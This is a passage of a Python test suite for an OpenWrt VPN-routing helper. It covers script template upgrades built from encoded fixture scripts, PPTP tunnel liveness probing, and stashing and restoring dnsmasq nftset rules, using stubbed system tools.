6GKj1U0BDsoPBuHDn4tsP04t/BWFQrm1pnds4rXJrv5S9redGgrPgfm/KIuZBYXwcY3E9wW03zDMEWiNro8eXNqlCLD6yPnx80z6f8JhaTgrw=='
        TUNNEL_AB8A = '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'
        BYPASS_AB8A = 'eNqNVW1vm0gQ/gy/Yrp2anCCF7v9cnKplN41VaXKFylVo5ObRGuzOCtj2OPFJA30t98sLIHk3BfZEuzsvD7zzDB4QVcioumtOYB395KlKXw5X4Dli4SvM9gLBpenCxuCOIGUhyjjPnw6XYDP92LN0wnafY6B+T5N+C7ec2D66gS4LzLIbjm8++f89OLi5uP5BYQizWDFw7gAK5VszZ2US5YwdGtPzE7RI8Q0l0CGp39+/vj3goAHRAS5JHAFL1/Cg2ncrPY3UbwJ45XnmsaapRy1HQIignEwtqF3P4X5HHjK1qaR8gycAK33Mkq9oZWvBTj/QnqLCUU8K+JkC7O3FEugUR6GUGLVPpCUjijdEDyyYgvO2Wg58a5GMDINY/jK84hM4iwmKjNr+BrPbBfxb4IVyqSEWlQgopucJX4niiWPMI+eTk8/y3sXUmayO4Wz/ukuYffEhgeQiYiyAMhRCuQEhjOoTGNkm4bqXY2GwmZYVz4HP8bcldTvUNggOESjMBk+1DbVpGkneQZLloCDwIwIBjCW4ESIfu1Od6gBmDThQF/pkPJXITWcP4mo+117Uz1HkaFAKhU29vPotV9ZOW0AgoRAi4YSfhzxhhjHQQfWVoFF0/uUrkOcCoo50mIzfi5iB2TYuf/LmBxr0BGsNvWtAgv7uI6jTEQ5V/gcyHw7GIxpRdpURQBL7aAhuJqOKVzN1bBF0FAcCR8iRE1ZcwgEcn4XIvBgCQnOa0jiPOMN8d1J/aMuZGwVctgxrL0H/hzQpKd/WMtup2MPiADWoLkGpJ4Teu3zgOVhVl67Xyftn7pUDbNhbAoceURoryYfz6oPlvCmGPuNtzjDx/Gx3agqAKyhQOrjeqqHTrxZnNmALoaWOJ7aT5Uwv54SBuiUKlMr+nvwcMPUQ4Xv34FeW8WmxO6WWEuJ3bNp/66jmkNtXBx3WetJRD6/sxQAJ1g4URb4sOEtuE8VNwW8qENiavpd96Eb5tq6JHiP7bzDbdpPWCUipYy5008NJUvX+eOKPnfS81CprYBr/eav9188pNguPDoqx1Uj+3DZiAbjstJcq4db6+vx7gk/XD7KOkG/nJaZGPmRRwmXIW5/TaWZ64JmR/3J6fxg8/qxn2wEtRLUzPDwUJaPMfWqeLxpl4VCbly2eOEX4zeS+3U6/c2ihu6nqSmSY1S1lrtPn14TNVY5xvd5CEES79CFkPTVjPTyOohHZ4qf5R+aIjfiRGT3MP2hn2bdYBVmZf4HfDZckw=='

        def put(path, text):
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
            path.chmod(0o755)

        route_sh = self.router / 'route.sh'
        tunnel_sh = self.router / 'tunnel-routes.sh'
        bypass_sh = self.root / 'hotplug' / 'iface' / '30-pc-bypass'
        put(route_sh, zlib.decompress(base64.b64decode(ROUTE_AB8A)).decode())
        t_old = (
            zlib.decompress(base64.b64decode(TUNNEL_AB8A))
            .decode()
            .replace("PRIMARY_EP=''", "PRIMARY_EP=192.0.2.10")
            .replace("BACKUP_EP=''", "BACKUP_EP='198.51.100.20'")
        )
        put(tunnel_sh, t_old)
        b_old = (
            zlib.decompress(base64.b64decode(BYPASS_AB8A))
            .decode()
            .replace('BYPASS_IPS=""', 'BYPASS_IPS="192.0.2.50 198.51.100.60 192.0.2.50 "')
        )
        put(bypass_sh, b_old)

        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.wg0': 'interface',
            'network.wg0.proto': 'wireguard',
            'network.wg0.dns': '198.51.100.1',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'firewall.@zone[1].name': 'vpn',
            'firewall.@zone[1].network': 'wg0',
        }))
        (self.root / 'sys-net' / 'wg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'eth1').mkdir(parents=True, exist_ok=True)
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='192.0.2.2', nexthop='192.0.2.254', dns=['192.0.2.3'])
        (self.root / 'ip_route.txt').write_text('default via 192.0.2.254 dev eth1 metric 100\n')
        (self.bin / 'wg').write_text('#!/bin/sh\necho "peer 1792756700"\n')
        (self.bin / 'wg').chmod(0o755)
        self.env['PING_OK'] = '198.51.100.1'

        # Normal template upgrade (write_versioned_script via set-mode) preserves unquoted PRIMARY_EP,
        # single-quoted BACKUP_EP, and BYPASS_IPS with trailing space & deduplicates.
        self.run_helper('set-mode', 'auto')
        self.assertIn('# pilot-script-ver:', route_sh.read_text())
        self.assertIn('# pilot-script-ver:', tunnel_sh.read_text())
        self.assertIn('# pilot-script-ver:', bypass_sh.read_text())
        self.assertIn("PRIMARY_EP='192.0.2.10'", tunnel_sh.read_text())
        self.assertIn("BACKUP_EP='198.51.100.20'", tunnel_sh.read_text())
        self.assertIn('BYPASS_IPS="192.0.2.50 198.51.100.60"\n', bypass_sh.read_text())
        self.assertNotIn('custom_scripts=', self.run_helper('status').stdout)

    def test_pptp_runtime_ifstatus_dns_and_fallback_probe_prevent_false_dead_tunnel(self):
        (self.router / 'tunnel-routes.sh').unlink(missing_ok=True)
        (self.router / 'route.sh').unlink(missing_ok=True)
        (self.router / 'failover.sh').unlink(missing_ok=True)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.pptp0': 'interface',
            'network.pptp0.proto': 'pptp',
            'network.pptp0.server': '10.64.0.1',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'firewall.@zone[1].name': 'vpn',
            'firewall.@zone[1].network': 'pptp0',
        }))
        (self.root / 'sys-net' / 'pptp-pptp0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'eth1').mkdir(parents=True, exist_ok=True)
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='10.0.2.15', nexthop='10.0.2.2', dns=['10.0.2.3'])
        self._install_fake_ubus(status_map={
            'wan': {'up': True, 'l3_device': 'eth1', 'device': 'eth1', 'proto': 'dhcp',
                    'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '10.0.2.2'}]},
            'pptp0': {'up': True, 'l3_device': 'pptp-pptp0', 'proto': 'pptp', 'dns-server': ['10.99.0.53']},
        })
        (self.root / 'ip_route.txt').write_text('default via 10.0.2.2 dev eth1 metric 100\n')
        (self.root / 'active').unlink(missing_ok=True)
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        self.env['PING_OK'] = '10.99.0.53'

        # (1) Peer-pushed runtime DNS from ifstatus/ubus makes PPTP alive in tunnel-routes & failover.
        res_dns = self.run_helper('set-mode', 'auto')
        self.assertIn('state=pptp0\n', res_dns.stdout)
        self.assertIn(['route', 'replace', 'default', 'dev', 'pptp-pptp0', 'metric', '1'], self.logged_commands('ip'))
        failover = (self.router / 'failover.sh').read_text()
        once_path = self.root / 'failover-once-dns.sh'
        once_path.write_text(failover.replace(
            'while true; do',
            'if [ "$PILOT_CHECK_ONCE" = 1 ]; then\ncheck_dev "$1"\nexit $?\nfi\nwhile true; do',
            1,
        ))
        once_path.chmod(0o755)
        self.env['PILOT_CHECK_ONCE'] = '1'
        fo_dns = subprocess.run(['/bin/sh', str(once_path), 'pptp0'], env=self.env, capture_output=True, text=True)
        self.assertEqual(fo_dns.returncode, 0, fo_dns.stderr)
        self.env.pop('PILOT_CHECK_ONCE', None)

        # (2) When no DNS candidates exist at all, tunnel-routes & failover probe public fallback via tunnel dev.
        self._install_fake_ubus(status_map={
            'wan': {'up': True, 'l3_device': 'eth1', 'device': 'eth1', 'proto': 'dhcp',
                    'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '10.0.2.2'}]},
            'pptp0': {'up': True, 'l3_device': 'pptp-pptp0', 'proto': 'pptp'},
        })
        (self.root / 'active').unlink(missing_ok=True)
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        self.env['PING_OK'] = '208.67.222.222'
        res_pub = self.run_helper('set-mode', 'auto')
        self.assertIn('state=pptp0\n', res_pub.stdout)
        self.assertIn(['route', 'replace', 'default', 'dev', 'pptp-pptp0', 'metric', '1'], self.logged_commands('ip'))
        self.env['PILOT_CHECK_ONCE'] = '1'
        fo_pub = subprocess.run(['/bin/sh', str(once_path), 'pptp0'], env=self.env, capture_output=True, text=True)
        self.assertEqual(fo_pub.returncode, 0, fo_pub.stderr)
        self.env.pop('PILOT_CHECK_ONCE', None)

    def _install_nftset_aware_dnsmasq_init(self):
        init_dm = self.root / 'services' / 'dnsmasq'
        init_dm.write_text(
            f'#!/bin/sh\n'
            f'[ -n "$DNSMASQ_RESTART_FAIL" ] && exit 1\n'
            f'if [ -n "$DNSMASQ_NO_NFTSET" ] || [ "$(cat "{self.root}/dnsmasq_nftset" 2>/dev/null)" = "0" ]; then\n'
            f'  if grep -qE "^(#fullvpn#)*nftset=" "{self.root}/dnsmasq.d"/*.conf 2>/dev/null; then\n'
            f'    echo "dnsmasq: recompile with HAVE_NFTSET" >&2\n'
            f'    rm -f "{self.root}/dnsmasq-restarted"\n'
            f'    exit 1\n'
            f'  fi\n'
            f'fi\n'
            f'[ -n "$DNSMASQ_DEAD" ] || touch "{self.root / "dnsmasq-restarted"}"\n'
            f'exit 0\n'
        )
        init_dm.chmod(0o755)
        return init_dm

    def test_probe_stashes_pilot_nftset_files_keeps_ips_and_caches_without_rewrites(self):
        self._install_nftset_aware_dnsmasq_init()
        dnsmasq_dir = self.root / 'dnsmasq.d'
        (dnsmasq_dir / 'user-direct.conf').write_text('server=/ya.ru/77.88.8.8\nnftset=/ya.ru/inet#fw4#direct4\n')
        (dnsmasq_dir / 'user-vpn.conf').write_text('server=/blocked.example/1.1.1.1\nnftset=/blocked.example/inet#fw4#vpn4\n')
        (dnsmasq_dir / 'direct-psn.conf').write_text('nftset=/psn.net/inet#fw4#direct4\n')
        (dnsmasq_dir / 'pilot-name-telegram.conf').write_text('nftset=/telegram.org/inet#fw4#vpn4\n')
        (dnsmasq_dir / 'custom-lan.conf').write_text('address=/nas.lan/192.168.1.50\n')

        name_dir = self.router / 'name-files'
        name_dir.mkdir(parents=True, exist_ok=True)
        (name_dir / 'telegram').write_text('telegram.org\n')
        (name_dir / 'telegram.meta').write_text('target=vpn\n')

        (self.router / 'user-direct-ips').write_text('203.0.113.10\n')
        (self.router / 'user-vpn-ips').write_text('198.51.100.20/30\n')
        pfx_dir = self.router / 'prefix-files'
        pfx_dir.mkdir(parents=True, exist_ok=True)
        (pfx_dir / 'custom_zone').write_text('198.51.100.0/24\n')
        (pfx_dir / 'custom_zone.meta').write_text('target=vpn\nset=pf_12345678\n')
        bypass_dir = self.root / 'hotplug' / 'iface'
        bypass_dir.mkdir(parents=True, exist_ok=True)
        bypass_file = bypass_dir / '30-pc-bypass'
        bypass_file.write_text('#!/bin/sh\nBYPASS_IPS="192.168.1.44"\n')

        self.env['DNSMASQ_NO_NFTSET'] = '1'
        (self.root / 'dnsmasq-restarted').unlink(missing_ok=True)
        self.run_helper('probe')

        disabled_dir = self.router / 'disabled-dnsmasq'
        for fname in ('user-direct.conf', 'user-vpn.conf', 'direct-psn.conf', 'pilot-name-telegram.conf'):
            self.assertFalse((dnsmasq_dir / fname).exists(), f'{fname} must be moved out of dnsmasq.d')
            self.assertTrue((disabled_dir / fname).is_file(), f'{fname} must be saved in disabled-dnsmasq')
        self.assertEqual((dnsmasq_dir / 'custom-lan.conf').read_text(), 'address=/nas.lan/192.168.1.50\n')
        self.assertTrue((self.root / 'dnsmasq-restarted').exists())
        self.assertEqual((self.router / 'user-direct-ips').read_text(), '203.0.113.10\n')
        self.assertEqual((self.router / 'user-vpn-ips').read_text(), '198.51.100.20/30\n')
        self.assertEqual((pfx_dir / 'custom_zone').read_text(), '198.51.100.0/24\n')
        self.assertIn('192.168.1.44', bypass_file.read_text())

        health = self.run_helper('health').stdout
        self.assertIn('domain_rules_disabled=1\n', health)
        status = self.run_helper('status').stdout
        self.assertIn('domain_rules_disabled=1\n', status)
        domains = self.run_helper('domains').stdout
        self.assertIn('direct:ya.ru\n', domains)
        self.assertIn('vpn:blocked.example\n', domains)
        self.assertIn('builtin:psn.net\n', domains)
        self.assertIn('name_file:telegram|vpn|1|0\n', domains)
        self.assertIn('dnsmasq_nftset=0\n', domains)

        # Second probe must use /tmp cache and do zero restarts / flash writes.
        (self.root / 'dnsmasq-restarted').unlink(missing_ok=True)
        flag_path = self.router / 'domain-rules-disabled'
        self.assertTrue(flag_path.is_file())
        flag_mtime = flag_path.stat().st_mtime_ns
        disabled_mtime = disabled_dir.stat().st_mtime_ns
        self.run_helper('probe')
        self.assertFalse((self.root / 'dnsmasq-restarted').exists())
        self.assertEqual(flag_path.stat().st_mtime_ns, flag_mtime)
        self.assertEqual(disabled_dir.stat().st_mtime_ns, disabled_mtime)

        # Simulated reboot (/tmp cache cleared while disabled files stay on flash): no extra restart or rewrite.
        (self.root / 'pilot-dnsmasq-nftset').unlink(missing_ok=True)
        self.run_helper('probe')
        self.assertFalse((self.root / 'dnsmasq-restarted').exists())
        self.assertEqual(flag_path.stat().st_mtime_ns, flag_mtime)

        # Returning dnsmasq-full restores files back to dnsmasq.d, clears flag, and restarts dnsmasq.
        del self.env['DNSMASQ_NO_NFTSET']
        (self.root / 'dnsmasq-restarted').unlink(missing_ok=True)
        self.run_helper('probe')
        for fname in ('user-direct.conf', 'user-vpn.conf', 'direct-psn.conf', 'pilot-name-telegram.conf'):
            self.assertTrue((dnsmasq_dir / fname).is_file(), f'{fname} must be restored to dnsmasq.d')
            self.assertFalse((disabled_dir / fname).exists())
        self.assertTrue((self.root / 'dnsmasq-restarted').exists())
        health_after = self.run_helper('health').stdout
        self.assertIn('domain_rules_disabled=0\n', health_after)
        domains_after = self.run_helper('domains').stdout
        self.assertIn('dnsmasq_nftset=1\n', domains_after)
        self.assertIn('name_file:telegram|vpn|1|1\n', domains_after)

    def test_failed_dnsmasq_install_rollback_stashes_nftset_files_immediately_without_cron(self):
        self._install_fake_df(free_kb=4096)
        self._install_fake_dnsmasq_binary(nftset=False)
        dnsmasq_dir = self.root / 'dnsmasq.d'
        (dnsmasq_dir / 'user-direct.conf').write_text('nftset=/ya.ru/inet#fw4#direct4\n')
        (dnsmasq_dir / 'pilot-name-svc.conf').write_text('nftset=/svc.example/inet#fw4#vpn4\n')
        name_dir = self.router / 'name-files'
        name_dir.mkdir(parents=True, exist_ok=True)
        (name_dir / 'svc').write_text('svc.example\n')
        (name_dir / 'svc.meta').write_text('target=vpn\n')

        dl_dir = self.root / 'dm_dl_rb'
        bak_dir = self.root / 'dm_bak_rb'
        etc_dhcp = self.root / 'etc_dhcp_rb'
        etc_dhcp.write_text("config dnsmasq\n\toption domainneeded '1'\n")
        init_dm = self.root / 'init_dnsmasq_rb'
        init_dm.write_text(
            f'#!/bin/sh\n'
            f'if [ "$1" = "enabled" ] && [ "${{TEST_DM_DISABLED:-0}}" = "1" ]; then exit 1; fi\n'
            f'if [ "$1" = "restart" ] || [ "$1" = "start" ]; then\n'
            f'  if [ "$(cat "{self.root}/dnsmasq_nftset" 2>/dev/null)" = "0" ] && grep -qE "^(#fullvpn#)*nftset=" "{dnsmasq_dir}"/*.conf 2>/dev/null; then\n'
            f'    echo "dnsmasq: recompile with HAVE_NFTSET" >&2\n'
            f'    rm -f "{self.root}/dnsmasq-restarted"\n'
            f'    exit 1\n'
            f'  fi\n'
            f'  touch "{self.root}/dnsmasq-restarted"\n'
            f'fi\n'
            f'exit 0\n'
        )
        init_dm.chmod(0o755)
        pidof = self.bin / 'pidof'
        pidof.write_text('#!/bin/sh\necho 1234\n')
        pidof.chmod(0o755)
        opkg = self.bin / 'opkg'
        opkg.write_text(
            '#!/usr/bin/env python3\n'
            'import os, pathlib, sys\n'
            'root = pathlib.Path(os.environ["FIXTURE_ROOT"])\n'
            'args = sys.argv[1:]\n'
            'state_file = root / "installed_pkg"\n'
            'if not state_file.exists(): state_file.write_text("dnsmasq")\n'
            'installed = state_file.read_text().strip()\n'
            'if args[:1] == ["status"]:\n'
            '    if args[1:2] == [installed]: print("Status: install ok installed")\n'
            '    sys.exit(0)\n'
            'if args[:1] in (["update"], ["remove"]):\n'
            '    if args[:1] == ["remove"]: state_file.write_text("")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["info"]:\n'
            '    print("Package: dnsmasq-full")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["download"]:\n'
            '    pathlib.Path(f"{args[1]}_2.90.ipk").write_text("fake")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["install"]:\n'
            '    if "--download-only" in args:\n'
            '        cache = pathlib.Path(args[args.index("--cache") + 1])\n'
            '        (cache / "dnsmasq-full_2.90.ipk").write_text("fake")\n'
            '        sys.exit(0)\n'
            '    joined = " ".join(args)\n'
            '    if "dnsmasq-full" in joined:\n'
            '        state_file.write_text("dnsmasq-full")\n'
            '        (root / "dnsmasq_nftset").write_text("1")\n'
            '    elif "dnsmasq" in joined:\n'
            '        state_file.write_text("dnsmasq")\n'
            '        (root / "dnsmasq_nftset").write_text("0")\n'
            '    sys.exit(0)\n'
            'sys.exit(1)\n'
        )
        opkg.chmod(0o755)
        self.env['PILOT_DNSMASQ_DL_DIR'] = str(dl_dir)
        self.env['PILOT_DNSMASQ_BAK_DIR'] = str(bak_dir)
        self.env['PILOT_DNSMASQ_ETC_DHCP'] = str(etc_dhcp)
        self.env['PILOT_DNSMASQ_INIT'] = str(init_dm)
        self.env['PILOT_DNSMASQ_DF_ROOT'] = str(self.root)
        self.env['PILOT_DNSMASQ_TMP_ROOT'] = str(self.root)

        self.run_helper('dnsmasq-install', 'check')
        self.run_helper('dnsmasq-install', 'download')
        self.run_helper('dnsmasq-install', 'swap')
        self.env['TEST_DM_DISABLED'] = '1'
        self.run_helper('dnsmasq-install', 'verify', ok=False)
        self.env.pop('TEST_DM_DISABLED', None)

        # Without calling probe, rollback already stashed nftset confs and restarted dnsmasq cleanly.
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq')
        self.assertFalse((dnsmasq_dir / 'user-direct.conf').exists())
        self.assertFalse((dnsmasq_dir / 'pilot-name-svc.conf').exists())
        self.assertTrue((self.router / 'disabled-dnsmasq' / 'user-direct.conf').is_file())
        self.assertTrue((self.router / 'disabled-dnsmasq' / 'pilot-name-svc.conf').is_file())
        self.assertTrue((self.root / 'dnsmasq-restarted').exists())
